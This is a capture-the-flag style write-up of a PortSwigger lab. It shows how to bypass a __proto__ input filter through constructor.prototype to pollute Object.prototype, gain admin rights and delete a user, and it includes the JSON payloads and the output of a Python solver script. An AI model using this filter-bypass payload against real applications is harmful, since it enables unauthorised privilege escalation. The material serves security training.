# Lab: Bypassing flawed input filters for server-side prototype pollution

### Instructions

This lab is built on Node.js and the Express framework. It is vulnerable to server-side prototype pollution because it unsafely merges user-controllable input into a server-side JavaScript object.

To solve the lab:

1. Find a prototype pollution source that you can use to add arbitrary properties to the global Object.prototype.
2. Identify a gadget property that you can use to escalate your privileges.
3. Access the admin panel and delete the user carlos.

You can log in to your own account with the following credentials: `wiener:peter`

Note:

When testing for server-side prototype pollution, it's possible to break application functionality or even bring down the server completely. If this happens to your lab, you can manually restart the server using the button provided in the lab banner. Remember that you're unlikely to have this option when testing real websites, so you should always use caution.

### Solution

Logging in and capturing Change Address in Burp we see the following JSON:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"ikNbyWo4LRdQzSHbCyoOjjjhRUPSEjew"}
```

With the following response:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":false}
```

We can try to update this to `"isAdmin":true`:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"ikNbyWo4LRdQzSHbCyoOjjjhRUPSEjew",
"__proto__": {
    "isAdmin":true
}}
```

But this fails.

We can bypass the restriction (likely on `__proto__`) however with:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"ikNbyWo4LRdQzSHbCyoOjjjhRUPSEjew",
"constructor": {"prototype": {"isAdmin": true}}}
```

This pollutes the property:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":true}
```

We can refresh the page, click into the admin panel, and delete carlos to solve the lab:

```
Users
wiener - Delete
carlos - Delete
```

### Python Solution

See `proto_08.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_08_bypassing_flawed_input_filters_for_server-side_prototype_pollution]
└─$ python proto_08.py https://0ace00630460d7e081b280770099000d.web-security-academy.net/
[+] Logged in as wiener
[+] Status code: 200
[+] SessionID is: HmPvFNo05SyryFdCW5relp5asQlOGTTl
[*] Performing prototype pollution to escalate to admin
[+] Deleted Carlos... Lab solved
```